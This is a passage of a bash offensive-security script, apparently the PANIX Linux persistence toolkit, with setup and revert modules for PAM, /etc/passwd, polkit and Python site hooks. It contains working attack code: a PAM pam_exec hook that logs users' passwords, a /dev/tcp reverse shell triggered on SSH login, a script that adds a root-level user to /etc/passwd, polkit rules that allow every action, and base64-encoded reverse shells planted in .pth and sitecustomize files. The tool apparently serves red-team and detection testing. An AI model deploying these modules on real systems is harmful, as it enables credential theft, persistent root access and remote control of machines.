				if [[ $? -eq 0 ]]; then
					chmod 700 /var/log/spy.sh
					if [[ $? -eq 0 ]]; then
						echo "[+] /var/log/spy.sh created and permissions set to 700."
					else
						echo "[-] Failed to set permissions on /var/log/spy.sh."
						exit 1
					fi
				else
					echo "[-] Failed to create /var/log/spy.sh."
					exit 1
				fi

				# Step 2: Create /var/log/panix.log
				echo "[+] Creating /var/log/panix.log..."

				touch /var/log/panix.log

				if [[ $? -eq 0 ]]; then
					chmod 770 /var/log/panix.log
					if [[ $? -eq 0 ]]; then
						echo "[+] /var/log/panix.log created and permissions set to 770."
					else
						echo "[-] Failed to set permissions on /var/log/panix.log."
						exit 1
					fi
				else
					echo "[-] Failed to create /var/log/panix.log."
					exit 1
				fi

				# Step 3: Append line to /etc/pam.d/
				echo "[+] Modifying $path"

				pam_line='auth optional pam_exec.so quiet expose_authtok /var/log/spy.sh'

				if grep -Fxq "$pam_line" "$path"; then
					echo "[+] The line is already present in $path."
				else
					echo "$pam_line" >> "$path"
					if [[ $? -eq 0 ]]; then
						echo "[+] Line added to $path."
					else
						echo "[-] Failed to modify $path."
						exit 1
					fi
				fi

				echo "[+] PAM_EXEC logging backdoor planted!"
				echo "Watch /var/log/panix.log for user passwords."

			# Inspired by: https://www.group-ib.com/blog/pluggable-authentication-module/
			elif [[ $backdoor -eq 1 ]]; then

				# Step 1: Create the reverse shell script /bin/pam_exec_backdoor.sh
				echo "[+] Creating reverse shell script at /bin/pam_exec_backdoor.sh..."
				echo -e "#!/bin/bash\nnohup setsid /bin/bash -c '/bin/bash -i >& /dev/tcp/$ip/$port 0>&1' &" > /bin/pam_exec_backdoor.sh

				if [[ $? -eq 0 ]]; then
					chmod 700 /bin/pam_exec_backdoor.sh
					if [[ $? -eq 0 ]]; then
						echo "[+] /bin/pam_exec_backdoor.sh created and permissions set to 700."
					else
						echo "[-] Failed to set permissions on /bin/pam_exec_backdoor.sh."
						exit 1
					fi
				else
					echo "[-] Failed to create /bin/pam_exec_backdoor.sh."
					exit 1
				fi

				# Step 2: Modify SSH PAM configuration
				pam_sshd_file="/etc/pam.d/sshd"
				pam_line="session    optional     pam_exec.so seteuid /bin/pam_exec_backdoor.sh"

				echo "[+] Modifying $pam_sshd_file to include the PAM_EXEC rule..."

				if grep -Fxq "$pam_line" "$pam_sshd_file"; then
					echo "[+] The PAM_EXEC rule is already present in $pam_sshd_file."
				else
					sed -i "1a ${pam_line}" "${pam_sshd_file}"
					if [[ $? -eq 0 ]]; then
						echo "[+] PAM_EXEC rule added to $pam_sshd_file."
					else
						echo "[-] Failed to modify $pam_sshd_file."
						exit 1
					fi
				fi

				# Step 3: Restart SSH service to apply changes
				echo "[+] Restarting SSH service to apply changes..."

				if systemctl restart sshd; then
					echo "[+] SSH service restarted successfully."
				else
					echo "[-] Failed to restart SSH service."
					exit 1
				fi

				echo "[+] PAM_EXEC reverse shell backdoor planted!"
				echo "Authenticate to trigger the reverse shell."
			fi
			;;
	esac

	echo "[+] PAM persistence established!"
}

# Revert Module: revert_pam.sh
revert_pam() {
	usage_revert_pam() {
		echo "Usage: ./panix.sh --revert pam"
		echo "Reverts any changes made by the setup_pam_persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	remove_rogue_pam() {
		echo "[+] Searching for rogue PAM module"
		# Check for the presence of the malicious PAM module
		pam_module_paths=(
			"/lib/security/pam_unix.so"
			"/usr/lib/security/pam_unix.so"
			"/usr/lib64/security/pam_unix.so"
			"/lib/x86_64-linux-gnu/security/pam_unix.so"
			"/usr/lib/x86_64-linux-gnu/security/pam_unix.so"
			"/lib64/security/pam_unix.so"
		)
		
		# Revert pam_unix.so with the pam_unix.so.bak backup 
		for pam_module in "${pam_module_paths[@]}"; do
			if [[ -f "$pam_module.bak" ]]; then
				mv -f "$pam_module.bak" "$pam_module"
				if [[ $? -eq 0 ]]; then
					echo "[+] Restored original PAM module '$pam_module'."
				else
					echo "[-] Failed to restore original PAM module '$pam_module'."
				fi
			fi
		done
	}

	# Function to remove malicious PAM_EXEC configurations and scripts
	remove_pam_exec_backdoor() {
		echo "[+] Removing PAM_EXEC backdoor..."

		# Remove the reverse shell script
		if [[ -f "/bin/pam_exec_backdoor.sh" ]]; then
			rm -f "/bin/pam_exec_backdoor.sh"
			if [[ $? -eq 0 ]]; then
				echo "[+] Removed '/bin/pam_exec_backdoor.sh'."
			else
				echo "[-] Failed to remove '/bin/pam_exec_backdoor.sh'."
			fi
		else
			echo "[-] '/bin/pam_exec_backdoor.sh' not found."
		fi

		# Remove the PAM_EXEC line from /etc/pam.d/sshd
		pam_sshd_file="/etc/pam.d/sshd"
		pam_line="session    optional     pam_exec.so seteuid /bin/pam_exec_backdoor.sh"
		if grep -Fxq "$pam_line" "$pam_sshd_file"; then
			sed -i "\|$pam_line|d" "$pam_sshd_file"
			echo "[+] Removed PAM_EXEC line from '$pam_sshd_file'."
		else
			echo "[-] PAM_EXEC line not found in '$pam_sshd_file'."
		fi

		# Restart SSH service
		echo "[+] Restarting SSH service..."
		if systemctl restart sshd; then
			echo "[+] SSH service restarted successfully."
		else
			echo "[-] Failed to restart SSH service."
		fi
	}

	# Function to remove PAM_EXEC logging backdoor
	remove_pam_exec_logging() {
		echo "[+] Removing PAM_EXEC logging backdoor..."

		# Remove the spy script
		if [[ -f "/var/log/spy.sh" ]]; then
			rm -f "/var/log/spy.sh"
			if [[ $? -eq 0 ]]; then
				echo "[+] Removed '/var/log/spy.sh'."
			else
				echo "[-] Failed to remove '/var/log/spy.sh'."
			fi
		else
			echo "[-] '/var/log/spy.sh' not found."
		fi

		# Remove the log file
		if [[ -f "/var/log/panix.log" ]]; then
			rm -f "/var/log/panix.log"
			if [[ $? -eq 0 ]]; then
				echo "[+] Removed '/var/log/panix.log'."
			else
				echo "[-] Failed to remove '/var/log/panix.log'."
			fi
		else
			echo "[-] '/var/log/panix.log' not found."
		fi

		# Remove the PAM_EXEC line from /etc/pam.d/common-auth
		pam_common_auth_file="/etc/pam.d/common-auth"
		pam_sshd_file_rhel="/etc/pam.d/sshd"
		pam_line='auth optional pam_exec.so quiet expose_authtok /var/log/spy.sh'
		if grep -Fxq "$pam_line" "$pam_common_auth_file"; then
			sed -i "\|$pam_line|d" "$pam_common_auth_file"
			echo "[+] Removed PAM_EXEC line from '$pam_common_auth_file'."
		elif grep -Fxq "$pam_line" "$pam_sshd_file_rhel"; then
			sed -i "\|$pam_line|d" "$pam_sshd_file_rhel"
			echo "[+] Removed PAM_EXEC line from '$pam_sshd_file_rhel'."
		else
			echo "[-] PAM_EXEC line not found in '$pam_common_auth_file'."
		fi
	}

	# Remove PAM_EXEC backdoor and logging
	remove_rogue_pam
	remove_pam_exec_backdoor
	remove_pam_exec_logging

	# Restore SELinux enforcing mode if it was disabled
	if command -v sestatus &>/dev/null && sestatus | grep -q "disabled"; then
		echo "[+] Restoring SELinux enforcing mode..."
		setenforce 1
		echo "[+] SELinux enforcing mode restored."
	fi

	return 0
}

# Module: setup_passwd_user.sh
setup_passwd_user() {
	local default=0
	local custom=0
	local username=""
	local password=""
	local passwd_string=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_passwd_user() {
		echo "Usage: ./panix.sh --passwd-user [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default settings"
		echo "  --username <username>        Specify the username"
		echo "  --password <password>        Specify the password"
		echo "--custom                     Use custom string"
		echo "  --passwd-string <string>     Specify the /etc/passwd string"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--username )
				shift
				username=$1
				;;
			--password )
				shift
				password=$1
				;;
			--passwd-string )
				shift
				passwd_string=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --passwd-user --default --username <username> --password <password>"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --passwd-user --custom --passwd-string <openssl generated passwd string>"
				exit 0
				;;
			--help|-h)
				usage_passwd_user
				exit 0
				;;
		
			* )
				echo "Invalid option for --passwd-user: $1"
				echo "Try './panix.sh --passwd-user --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --passwd-user --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $username || -z $password ]]; then
			echo "Error: --username and --password must be specified with --default."
			echo "Try './panix.sh --passwd-user --help' for more information."
			exit 1
		fi

		if ! command -v openssl &> /dev/null; then
			echo "Error: openssl is not installed on this system. Use --custom with --passwd-string instead."
			exit 1
		fi

		openssl_password=$(openssl passwd "$password")
		if [[ $? -eq 0 ]]; then
			echo "$username:$openssl_password:0:0:root:/root:/bin/bash" >> /etc/passwd
			echo "[+] User $username added to /etc/passwd with root privileges."
		else
			echo "[-] Failed to generate password hash with openssl."
			exit 1
		fi

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $passwd_string ]]; then
			echo "Error: --passwd-string must be specified with --custom."
			echo "Try './panix.sh --passwd-user --help' for more information."
			exit 1
		fi

		echo "$passwd_string" >> /etc/passwd
		echo "[+] Custom passwd string added to /etc/passwd."
	else
		echo "Error: Either --default or --custom must be specified for --passwd-user."
		echo "Try './panix.sh --passwd-user --help' for more information."
		exit 1
	fi
	echo "[+] /etc/passwd persistence established!"
}

# Revert Module: revert_passwd_user.sh
revert_passwd_user() {
	usage_revert_passwd_user() {
		echo "Usage: ./panix.sh --revert passwd-user"
		echo "Reverts any changes made by the setup_passwd_user module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to backup /etc/passwd before making changes
	backup_passwd() {
		if [[ ! -f /etc/passwd.backup ]]; then
			cp /etc/passwd /etc/passwd.backup
			echo "[+] Backup of /etc/passwd created at /etc/passwd.backup."
		else
			echo "[!] Backup of /etc/passwd already exists at /etc/passwd.backup."
		fi
	}

	# Function to remove a user entry from /etc/passwd
	remove_user_entry() {
		local user="$1"
		if grep -q "^${user}:" /etc/passwd; then
			sed -i "\|^${user}:|d" /etc/passwd
			echo "[+] Removed user '$user' from /etc/passwd."
		else
			echo "[-] User '$user' not found in /etc/passwd."
		fi
	}

	# Function to check if a user is a legitimate system user
	is_system_user() {
		local user="$1"
		local system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")
		for sys_user in "${system_users[@]}"; do
			if [[ "$user" == "$sys_user" ]]; then
				return 0
			fi
		done
		return 1
	}

	# Backup /etc/passwd
	backup_passwd

	# Define system users for pattern matching
	system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

	# Create a regex pattern for system users, set IFS locally
	system_users_pattern=$(IFS='|'; printf "%s|" "${system_users[@]}")
	system_users_pattern=${system_users_pattern%|}  # Remove trailing '|'

	# Properly escape regex special characters
	system_users_pattern=$(echo "$system_users_pattern" | sed 's/[.^$*+?()[\]{}|\/]/\\&/g')

	# Remove default setup entries: users with UID=0 and shell=/bin/bash, excluding system users
	echo "[+] Removing default setup user entries..."
	malicious_users=$(awk -F: '($3 == "0") && ($7 == "/bin/bash") {print $1}' /etc/passwd)

	if [[ -n "$malicious_users" ]]; then
		for user in $malicious_users; do
			if ! is_system_user "$user"; then
				echo "[+] Identified malicious user: '$user'"
				remove_user_entry "$user"

				# Optionally, remove the user account from the system
				if id "$user" &>/dev/null; then
					userdel -r "$user" && echo "[+] User account '$user' deleted from the system."
				else
					echo "[-] User account '$user' does not exist on the system."
				fi
			else
				echo "[-] Legitimate system user '$user' found. Skipping."
			fi
		done
	else
		echo "[-] No default setup user entries found to remove."
	fi

	# Remove custom setup entries by searching for suspicious entries
	echo "[+] Searching for custom setup passwd entries..."

	# Example pattern: usernames that are not in the system users list and have UID >= 65536
	all_users=$(awk -F: '{print $1}' /etc/passwd)

	# Iterate through all users
	for user in $all_users; do
		if [[ "$user" =~ ^($system_users_pattern)$ ]]; then
			continue  # Skip legitimate system users
		fi

		# Check if the user has UID >= 65536 and shell=/bin/bash
		user_info=$(grep "^$user:" /etc/passwd)
		uid=$(echo "$user_info" | awk -F: '{print $3}')
		shell=$(echo "$user_info" | awk -F: '{print $7}')

		if [[ "$uid" -ge 65536 && "$shell" == "/bin/bash" ]]; then
			echo "[+] Identified suspicious user: '$user'"
			remove_user_entry "$user"

			# Optionally, remove the user account from the system
			if id "$user" &>/dev/null; then
				userdel -r "$user" && echo "[+] User account '$user' deleted from the system."
			else
				echo "[-] User account '$user' does not exist on the system."
			fi
		fi
	done

	echo "[!] If any legitimate users were removed unintentionally, restore from the backup."
	echo "[!] Run 'sudo cp /etc/passwd.backup /etc/passwd' to restore the original /etc/passwd file if necessary."

	return 0
}

# Module: setup_password_change.sh
setup_password_change() {
	local username=""
	local password=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_password_change() {
		echo "Usage: ./panix.sh --password-change [OPTIONS]"
		echo "--examples                 Display command examples"
		echo "--username <username>      Specify the username"
		echo "--password <password>      Specify the new password"
		echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--username )
				shift
				username=$1
				;;
			--password )
				shift
				password=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --password-change --username <username> --password <password>"
				exit 0
				;;
			--help|-h)
				usage_password_change
				exit 0
				;;
			* )
				echo "Invalid option for --password-change: $1"
				echo "Try './panix.sh --password-change --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $username || -z $password ]]; then
		echo "Error: --username and --password must be specified."
		echo "Try './panix.sh --password-change --help' for more information."
		exit 1
	fi

	echo "$username:$password" | chpasswd

	if [[ $? -eq 0 ]]; then
		echo "[+] Password for user $username has been changed."
	else
		echo "[-] Failed to change password for user $username."
		exit 1
	fi
}

# Revert Module: revert_password_change.sh
revert_password_change() {

	echo "[!] Function setup_password_change does not have a revert function."
	return 1

	usage_revert_password_change() {
		echo "Usage: ./panix.sh --revert password-change"
		echo "Reverts any changes made by the setup_password_change module."
	}
}

# Module: setup_polkit.sh
setup_polkit() {
	local polkit_version=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_polkit() {
		echo "Usage: sudo ./panix.sh --polkit"
		echo "--examples            Display command examples"
		echo "--help|-h             Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --polkit"
				exit 0
				;;
			--help | -h )
				usage_polkit
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try 'sudo ./panix.sh --polkit --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Ensure bc is installed for version comparison.
	if ! command -v bc &>/dev/null; then
		echo "Error: bc is required for version comparison. Please install bc (e.g., sudo apt install bc or sudo yum install bc)."
		exit 1
	fi

	# Check polkit version.
	if command -v pkaction &>/dev/null; then
		# Modified regex to match integer versions or dotted versions.
		polkit_version=$(pkaction --version | grep -oE '[0-9]+(\.[0-9]+){0,2}')
	else
		echo "[-] Error: Polkit is not installed."
		exit 1
	fi

	if [[ -z $polkit_version ]]; then
		echo "[-] Error: Unable to determine polkit version."
		exit 1
	fi

	# Compare version. For versions output as integers (like "124") this will treat them as greater than 0.106.
	if [[ $(echo "$polkit_version < 0.106" | bc -l) -eq 1 ]]; then
		echo "[!] Polkit version < 0.106 detected. Setting up persistence using .pkla files."

		# Ensure directory structure exists.
		mkdir -p /etc/polkit-1/localauthority/50-local.d/

		# Write the .pkla file.
		cat <<-EOF > /etc/polkit-1/localauthority/50-local.d/panix.pkla
		[Allow Everything]
		Identity=unix-user:*
		Action=*
		ResultAny=yes
		ResultInactive=yes
		ResultActive=yes
		EOF

		echo "[+] Persistence established via .pkla file."
	else
		echo "[!] Polkit version >= 0.106 detected. Setting up persistence using .rules files."

		# Ensure directory structure exists.
		mkdir -p /etc/polkit-1/rules.d/

		# Write the .rules file.
		cat <<-EOF > /etc/polkit-1/rules.d/99-panix.rules
		polkit.addRule(function(action, subject) {
			return polkit.Result.YES;
		});
		EOF

		echo "[+] Persistence established via .rules file."
	fi

	# Restart polkit.
	if systemctl restart polkit; then
		echo "[+] Polkit service restarted."
	else
		echo "[-] Failed to restart polkit service."
		exit 1
	fi

	echo "[!] Run pkexec su - to test the persistence."
}

# Revert Module: revert_polkit.sh
revert_polkit() {
    usage_revert_polkit() {
        echo "Usage: ./panix.sh --revert polkit"
        echo "Reverts any changes made by the setup_polkit module."
    }

    # Ensure the function is run as root
    if ! check_root; then
        echo "Error: This function can only be run as root."
        return 1
    fi

    # Function to remove a file if it exists
    remove_file() {
        local file_path="$1"
        if [[ -f "$file_path" ]]; then
            rm -f "$file_path"
            echo "[+] Removed file: $file_path"
        else
            echo "[-] File not found: $file_path"
        fi
    }

    # Remove .pkla persistence file
    pkla_path="/etc/polkit-1/localauthority/50-local.d/panix.pkla"
    echo "[+] Checking for .pkla persistence file..."
    if [[ -f "$pkla_path" ]]; then
        remove_file "$pkla_path"
    else
        echo "[-] .pkla file not found: $pkla_path"
    fi

    # Remove .rules persistence file
    rules_path="/etc/polkit-1/rules.d/99-panix.rules"
    echo "[+] Checking for .rules persistence file..."
    if [[ -f "$rules_path" ]]; then
        remove_file "$rules_path"
    else
        echo "[-] .rules file not found: $rules_path"
    fi

    # Restart polkit service to apply changes
    echo "[+] Restarting polkit service..."
    if systemctl restart polkit; then
        echo "[+] Polkit service restarted successfully."
    else
        echo "[-] Failed to restart polkit service."
    fi

    return 0
}

# Module: setup_python_pth.sh
setup_python_pth() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local mechanism=""
	local command=""
	local path=""

	if ! command -v python3 &>/dev/null; then
		echo "Error: 'python3' is not installed. Please install Python 3 to use this mechanism."
		exit 1
	fi

	usage_python_pth() {
		echo "Usage: ./panix.sh --python-pth [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default Python persistence settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --pth | --sitecustomize | --usercustomize  Specify the mechanism to use"
		echo "--custom                                Use custom Python persistence settings"
		echo "  --command <command>                     Specify custom file content"
		echo "  --path <path>                           Specify custom file path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--pth | --sitecustomize | --usercustomize )
				mechanism=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --pth"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --sitecustomize"
				echo "./panix.sh --python-pth --default --ip 10.10.10.10 --port 1337 --usercustomize"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --python-pth --custom --command \"import os; os.system('whoami')\" --path \"/usr/lib/python3/dist-packages/panix.pth\""
				echo "./panix.sh --python-pth --custom --command \"import os; os.system('id')\" --path \"\$HOME/.local/lib/python3.11/site-packages/panix.pth\""
				exit 0
				;;
			--help|-h )
				usage_python_pth
				exit 0
				;;
			* )
				echo "Invalid option for --python-pth: $1"
				echo "Try './panix.sh --python-pth --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --pth, --sitecustomize, or --usercustomize."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Generate the base64-encoded reverse shell payload
		local payload
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &"
		local encoded_payload
		encoded_payload=$(echo -n "$payload" | base64 -w0)

		# Determine target directory for .pth files
		local target_dir=""

		if check_root; then
			# System-wide: find the first available site-packages or dist-packages directory
			local site_dirs
			site_dirs=$(python3 -c "import site; dirs = site.getsitepackages(); print('\n'.join(dirs))" 2>/dev/null)

			if [[ -z $site_dirs ]]; then
				echo "Error: Could not determine Python site-packages directories."
				exit 1
			fi

			# Pick the first directory that exists
			while IFS= read -r dir; do
				if [[ -d "$dir" ]]; then
					target_dir="$dir"
					break
				fi
			done <<< "$site_dirs"

			# If no existing directory was found, try to create the first one
			if [[ -z $target_dir ]]; then
				target_dir=$(echo "$site_dirs" | head -n1)
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		else
			# User-level: use user site-packages
			target_dir=$(python3 -m site --user-site 2>/dev/null)

			if [[ -z $target_dir ]]; then
				echo "Error: Could not determine Python user site-packages directory."
				exit 1
			fi

			# Create the directory if it doesn't exist
			if [[ ! -d "$target_dir" ]]; then
				mkdir -p "$target_dir"
				if [[ $? -ne 0 ]]; then
					echo "Error: Could not create directory $target_dir."
					exit 1
				fi
			fi
		fi

		echo "[*] Target directory: $target_dir"

		case $mechanism in
		# Reference: https://dfir.ch/posts/publish_python_pth_extension/
		# Reference: https://www.volexity.com/blog/2024/04/12/zero-day-exploitation-of-unauthenticated-remote-code-execution-vulnerability-in-globalprotect-cve-2024-3400/
			--pth )
				local pth_file="${target_dir}/panix.pth"
				echo "import os; os.system('echo ${encoded_payload} | base64 -d | bash') # PANIX" > "$pth_file"
				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious .pth file created at: $pth_file"
				else
					echo "Error: Failed to create .pth file at $pth_file."
					exit 1
				fi
				;;
			--sitecustomize )
				# Python only imports sitecustomize.py once, from the first
				# location found in sys.path. On Debian/Ubuntu a system
				# sitecustomize.py often lives in /usr/lib/python3/dist-packages/.
				# If we create a second copy in a later path it is never loaded.
				# Therefore we must inject into the existing file (or create one
				# in the right location if none exists yet).
				local existing_sitecustomize
				existing_sitecustomize=$(python3 -c "import sitecustomize; print(sitecustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_sitecustomize" && -f "$existing_sitecustomize" ]]; then
					target_file="$existing_sitecustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing sitecustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing sitecustomize.py — create one in target_dir
					target_file="${target_dir}/sitecustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious sitecustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy sitecustomize.py at $target_file."
					exit 1
				fi
				;;
			--usercustomize )
				# Same logic as sitecustomize: inject into existing file if present.
				local existing_usercustomize
				existing_usercustomize=$(python3 -c "import usercustomize; print(usercustomize.__file__)" 2>/dev/null)

				local target_file
				if [[ -n "$existing_usercustomize" && -f "$existing_usercustomize" ]]; then
					target_file="$existing_usercustomize"
					cp "$target_file" "${target_file}.bak"
					echo "[*] Existing usercustomize.py backed up to ${target_file}.bak"
					# Append our payload to the existing file
					printf '\nimport os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" >> "$target_file"
				else
					# No existing usercustomize.py — create one in target_dir
					target_file="${target_dir}/usercustomize.py"
					printf 'import os; os.system('"'"'echo %s | base64 -d | bash'"'"') # PANIX\n' "$encoded_payload" > "$target_file"
				fi

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious usercustomize.py deployed at: $target_file"
				else
					echo "Error: Failed to deploy usercustomize.py at $target_file."
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --python-pth --help' for more information."
			exit 1
		fi

		# Create parent directory if it doesn't exist
		local parent_dir
		parent_dir=$(dirname "$path")
		if [[ ! -d "$parent_dir" ]]; then
			mkdir -p "$parent_dir"
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		echo "$command" > "$path"
		if [[ $? -eq 0 ]]; then
			echo "[+] Custom Python persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --python-pth."
		echo "Try './panix.sh --python-pth --help' for more information."
		exit 1
	fi

	echo "[+] Python .pth persistence established!"
}

# Revert Module: revert_python_pth.sh
revert_python_pth() {
	usage_revert_python_pth() {
		echo "Usage: ./panix.sh --revert python-pth"
		echo "Reverts any changes made by the setup_python_pth module."
	}

	local found=0

	# Collect all site-packages/dist-packages directories to scan.
	# NOTE: We intentionally avoid calling python3 here, because the
	# persistence payload would fire on any python3 invocation.
	# Instead, we discover paths via filesystem globbing.
	local dirs_to_scan=()

	if check_root; then
		# System-wide: scan stdlib dirs (where sitecustomize.py often lives)
		# as well as all known site-packages and dist-packages directories
		for pydir in /usr/lib/python3* \
					 /usr/local/lib/python3* \
					 /usr/lib/python*/site-packages \
					 /usr/lib/python*/dist-packages \
					 /usr/lib/python3/dist-packages \
					 /usr/local/lib/python*/site-packages \
					 /usr/local/lib/python*/dist-packages; do
			if [[ -d "$pydir" ]]; then
				dirs_to_scan+=("$pydir")
			fi
		done

		# Also scan user site-packages for all users
		for user_home in /home/* /root; do
			if [[ -d "$user_home" ]]; then
				for pydir in "$user_home"/.local/lib/python*/site-packages; do
					if [[ -d "$pydir" ]]; then
						dirs_to_scan+=("$pydir")
					fi
				done
			fi
		done
	else
		# Non-root: only scan user site-packages
		for pydir in "$HOME"/.local/lib/python*/site-packages; do
			if [[ -d "$pydir" ]]; then
				dirs_to_scan+=("$pydir")
			fi
		done
	fi

	# Deduplicate the list (globs may overlap)
	local unique_dirs=()
	local seen=""
	for d in "${dirs_to_scan[@]}"; do
		local resolved
		resolved=$(realpath "$d" 2>/dev/null) || resolved="$d"
		if [[ ":$seen:" != *":$resolved:"* ]]; then
			unique_dirs+=("$d")
			seen="${seen}:${resolved}"
		fi
	done
	dirs_to_scan=("${unique_dirs[@]}")

	if [[ ${#dirs_to_scan[@]} -eq 0 ]]; then
		echo "[-] No Python directories found to scan."
		return 0
	fi

	for dir in "${dirs_to_scan[@]}"; do
		echo "[*] Scanning directory: $dir"

		# Remove panix.pth files
		if [[ -f "${dir}/panix.pth" ]]; then
			rm -f "${dir}/panix.pth"
			echo "[+] Removed malicious .pth file: ${dir}/panix.pth"
			found=1
		fi

		# Also check for any .pth files containing the PANIX marker
		for pth_file in "${dir}"/*.pth; do
			if [[ -f "$pth_file" ]] && grep -q "# PANIX" "$pth_file" 2>/dev/null; then
				rm -f "$pth_file"
				echo "[+] Removed PANIX-marked .pth file: $pth_file"
				found=1
			fi
		done

		# Handle sitecustomize.py
		if [[ -f "${dir}/sitecustomize.py" ]]; then
			if grep -q "# PANIX" "${dir}/sitecustomize.py" 2>/dev/null; then
				if [[ -f "${dir}/sitecustomize.py.bak" ]]; then
					# Restore from backup (covers both injected and freshly created cases)
					mv "${dir}/sitecustomize.py.bak" "${dir}/sitecustomize.py"
					echo "[+] Restored sitecustomize.py from backup in: $dir"
				else
					# No backup: check if the file has non-PANIX content
					local non_panix_lines
					non_panix_lines=$(grep -cv "# PANIX" "${dir}/sitecustomize.py" 2>/dev/null)
					if [[ "$non_panix_lines" -gt 0 ]]; then
						# File has other content — only remove the injected PANIX lines
						sed -i '/# PANIX/d' "${dir}/sitecustomize.py"
						echo "[+] Removed injected PANIX lines from sitecustomize.py in: $dir"
					else
						# File only contains PANIX lines — safe to remove entirely
						rm -f "${dir}/sitecustomize.py"
						echo "[+] Removed malicious sitecustomize.py from: $dir"
					fi
				fi
				found=1
			fi
		fi

		# Handle usercustomize.py
		if [[ -f "${dir}/usercustomize.py" ]]; then
			if grep -q "# PANIX" "${dir}/usercustomize.py" 2>/dev/null; then
				if [[ -f "${dir}/usercustomize.py.bak" ]]; then
					# Restore from backup
					mv "${dir}/usercustomize.py.bak" "${dir}/usercustomize.py"
					echo "[+] Restored usercustomize.py from backup in: $dir"
				else
					# No backup: check if the file has non-PANIX content
					local non_panix_lines
					non_panix_lines=$(grep -cv "# PANIX" "${dir}/usercustomize.py" 2>/dev/null)
					if [[ "$non_panix_lines" -gt 0 ]]; then
						# File has other content — only remove the injected PANIX lines
						sed -i '/# PANIX/d' "${dir}/usercustomize.py"
						echo "[+] Removed injected PANIX lines from usercustomize.py in: $dir"
					else
						# File only contains PANIX lines — safe to remove entirely
						rm -f "${dir}/usercustomize.py"
						echo "[+] Removed malicious usercustomize.py from: $dir"
					fi
				fi
				found=1
			fi
		fi
	done

